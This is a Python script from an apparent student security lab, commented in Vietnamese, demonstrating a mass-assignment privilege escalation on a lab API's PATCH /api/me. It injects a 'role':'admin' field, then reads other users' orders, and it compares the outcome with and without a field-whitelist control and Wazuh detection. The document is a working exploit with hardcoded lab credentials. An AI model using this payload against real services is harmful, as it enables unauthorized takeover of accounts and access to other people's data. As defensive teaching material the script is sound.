#!/usr/bin/env python3
"""KB4 — Mass Assignment / leo quyền ở PATCH /api/me (OWASP API3:2023), chạy trên Kali.

Mô phỏng: một customer hợp lệ gửi thêm trường `role` vào PATCH /api/me để tự nâng mình lên admin.
Đây là lỗ hổng mass assignment: handler Before gán mọi trường client gửi vào bản ghi User.

Luồng:
  1. Đăng nhập bằng một tài khoản customer bình thường
  2. GET /api/me xác nhận role hiện tại = customer
  3. PATCH /api/me với {"full_name": "...", "role": "admin"}
  4. GET /api/me xác nhận role đã đổi
  5. Chuỗi demo: dùng quyền admin vừa có, đọc đơn hàng của người khác qua GET /api/orders/{id}

Before (PROPERTY_AUTHZ=off): handler gán mọi trường khớp cột User → 200, customer thành admin.
After  (PROPERTY_AUTHZ=on):  schema chỉ nhận full_name, email; trường lạ → 422, leo quyền thất bại.

Control là whitelist trường (deterministic), không phải ngưỡng — không lách được bằng pacing.
Phát hiện: mỗi lần role đổi, app ghi log_type=audit, event_type=role_change (route gây ra). Role đổi qua
route khác PATCH /api/admin/users/{id}/role là bất thường chắc chắn → rule Wazuh mức cao.

Control của KB4 là PROPERTY_AUTHZ, độc lập với DPoP. Server DPOP=off:
    python3 kb4_mass_assignment.py --target https://192.168.50.30 --insecure
    python3 kb4_mass_assignment.py --target https://192.168.50.30 --insecure --user bao --pass iloveyou
Server DPOP=on (After đầy đủ): thêm --dpop — kẻ tấn công là customer hợp lệ, tự sinh khóa và ký proof cho phiên
của chính mình (cần PyJWT + cryptography). DPoP không chặn KB4; chặn là nhờ whitelist trường.
"""

import argparse
import json
import ssl
import sys
import urllib.error
import urllib.request
from pathlib import Path

RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
BOLD = "\033[1m"
RESET = "\033[0m"


def load_dpop_key():
    """--dpop: kẻ tấn công TỰ SINH một khóa DPoP (EC P-256) và ký proof bằng khóa đó (common/dpop.py ở gốc repo).

    DPoP gắn token với khóa của client, không ngăn ai tự tạo khóa cho phiên của chính mình — nên nó không phải
    control của kịch bản này. Cần PyJWT + cryptography (pip install pyjwt cryptography)."""
    repo_root = Path(__file__).resolve().parent.parent
    if str(repo_root) not in sys.path:
        sys.path.insert(0, str(repo_root))
    try:
        from common.dpop import DPoPKey
    except ImportError as exc:
        print(f"{RED}--dpop cần PyJWT + cryptography (common/dpop.py): pip install pyjwt cryptography ({exc}){RESET}")
        sys.exit(1)
    return DPoPKey.generate()


def auth_headers(key, method: str, url: str, token: str | None = None) -> dict[str, str]:
    """Header xác thực: Bearer khi không có khóa; có khóa thì scheme DPoP + proof (kèm ath nếu có token)."""
    headers = {}
    if token is not None:
        headers["Authorization"] = f"{'DPoP' if key is not None else 'Bearer'} {token}"
    if key is not None:
        headers["DPoP"] = key.make_proof(method, url, access_token=token)
    return headers

# Khóa DPoP của phiên tấn công (None = server DPOP=off, dùng Bearer). Đặt một lần trong attack().
_KEY = None


def _request(method: str, url: str, ctx, token: str | None = None, payload: dict | None = None) -> tuple[int, dict | None]:
    """Gửi một request JSON, trả (status, body_dict_hoặc_None)."""
    data = json.dumps(payload).encode() if payload is not None else None
    headers = {}
    if payload is not None:
        headers["Content-Type"] = "application/json"
    headers.update(auth_headers(_KEY, method, url, token))
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as exc:
        raw = exc.read()
        try:
            return exc.code, json.loads(raw) if raw else None
        except json.JSONDecodeError:
            return exc.code, None


def do_login(target: str, username: str, password: str, ctx) -> str:
    """POST /auth/login → access_token."""
    status, data = _request("POST", f"{target}/auth/login", ctx, payload={"username": username, "password": password})
    if status != 200 or not data or "access_token" not in data:
        raise RuntimeError(f"đăng nhập thất bại (status {status})")
    return data["access_token"]


def attack(target: str, username: str, password: str, insecure: bool, dpop: bool = False) -> None:
    global _KEY
    ctx = ssl._create_unverified_context() if insecure else None
    _KEY = load_dpop_key() if dpop else None

    print(f"{CYAN}{BOLD}[*] KB4 — Mass Assignment / leo quyền (PATCH /api/me){RESET}")
    print(f"    Target : {target}")
    print(f"    User   : {username}")
    print()

    # ── Bước 1: Đăng nhập ──
    print(f"{CYAN}[Bước 1] Đăng nhập bằng tài khoản customer...{RESET}")
    try:
        token = do_login(target, username, password, ctx)
    except Exception as exc:
        print(f"  {RED}{exc}{RESET}")
        sys.exit(1)
    print(f"  {GREEN}Access token: {token[:30]}…{RESET}")

    # ── Bước 2: Role hiện tại ──
    print(f"\n{CYAN}[Bước 2] Xác nhận role hiện tại (GET /api/me)...{RESET}")
    status, me = _request("GET", f"{target}/api/me", ctx, token=token)
    if status != 200 or not me:
        print(f"  {RED}{status} — không đọc được /api/me{RESET}")
        sys.exit(1)
    role_before = me.get("role", "?")
    print(f"  username : {me.get('username', '?')}")
    print(f"  role     : {BOLD}{role_before}{RESET}")

    # ── Bước 3: Gửi role trong PATCH /api/me ──
    print(f"\n{CYAN}[Bước 3] PATCH /api/me với payload kèm trường role...{RESET}")
    payload = {"full_name": f"{username} (pwned)", "role": "admin"}
    print(f"  Payload: {json.dumps(payload, ensure_ascii=False)}")
    status3, body3 = _request("PATCH", f"{target}/api/me", ctx, token=token, payload=payload)

    if status3 == 200 and body3 and body3.get("role") == "admin":
        print(f"  {RED}{BOLD}200 OK — LEO QUYỀN THÀNH CÔNG! role: {role_before} → {body3.get('role')}{RESET}")
        print(f"  {RED}  Mass assignment: server gán cả trường role client tự thêm (PROPERTY_AUTHZ=off){RESET}")
        _demo_chain(target, token, ctx)
        result = "escalated"
    elif status3 == 422:
        print(f"  {GREEN}{BOLD}422 Unprocessable — BỊ CHẶN!{RESET}")
        print(f"  {GREEN}  Schema chỉ nhận full_name, email; trường role bị từ chối (PROPERTY_AUTHZ=on){RESET}")
        # Xác nhận role không đổi
        _, me_after = _request("GET", f"{target}/api/me", ctx, token=token)
        if me_after:
            print(f"  {GREEN}  Role sau khi thử: {me_after.get('role', '?')} (không đổi){RESET}")
        result = "blocked"
    else:
        detail = body3.get("detail") if body3 else None
        print(f"  {YELLOW}{status3} — kết quả khác mong đợi{f' ({detail})' if detail else ''}{RESET}")
        result = "other"

    # ── Tóm tắt ──
    print(f"\n{'═' * 60}")
    if result == "escalated":
        print(f"{RED}{BOLD}KẾT QUẢ: TRƯỚC (Before) — Leo quyền THÀNH CÔNG{RESET}")
        print(f"  • PROPERTY_AUTHZ=off → PATCH /api/me gán mọi trường, kể cả role")
        print(f"  • Customer thành admin chỉ bằng một request")
        print(f"  • Với quyền admin, đọc được đơn của mọi người kể cả khi OBJECT_AUTHZ=on")
    elif result == "blocked":
        print(f"{GREEN}{BOLD}KẾT QUẢ: SAU (After) — Leo quyền BỊ CHẶN{RESET}")
        print(f"  • PROPERTY_AUTHZ=on → schema whitelist chỉ full_name, email")
        print(f"  • Trường role bị loại → 422, role giữ nguyên")
    print(f"{'═' * 60}")
    print(f"  → Kiểm tra Wazuh: log_type=audit, event_type=role_change (nếu role đổi)")


def _demo_chain(target: str, token: str, ctx) -> None:
    """Chuỗi demo: với quyền admin vừa có, đọc đơn hàng của người khác."""
    print(f"\n{CYAN}[Bước 4] Chuỗi demo: dùng quyền admin đọc đơn hàng người khác...{RESET}")
    read = 0
    for order_id in range(1, 6):
        status, order = _request("GET", f"{target}/api/orders/{order_id}", ctx, token=token)
        if status == 200 and order:
            owner = order.get("user_id", "?")
            total = order.get("total", "?")
            print(f"  {RED}[đơn {order_id}] 200 — owner=user#{owner}, total={total}{RESET}")
            read += 1
    print(f"  {RED}{BOLD}→ Đọc được {read} đơn hàng của người khác bằng quyền admin vừa chiếm{RESET}")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="KB4 mass assignment (lab đồ án).")
    parser.add_argument("--target", default="https://192.168.50.30", help="URL gốc")
    parser.add_argument("--user", default="trang", help="username customer (mặc định: trang)")
    parser.add_argument("--pass", dest="password", default="123456", help="password (mặc định: 123456)")
    parser.add_argument("--insecure", action="store_true", help="bỏ qua cert tự ký")
    parser.add_argument("--dpop", action="store_true", help="server DPOP=on: tự sinh khóa và ký proof")
    args = parser.parse_args(argv)

    attack(args.target.rstrip("/"), args.user, args.password, args.insecure, dpop=args.dpop)
    return 0


if __name__ == "__main__":
    sys.exit(main())
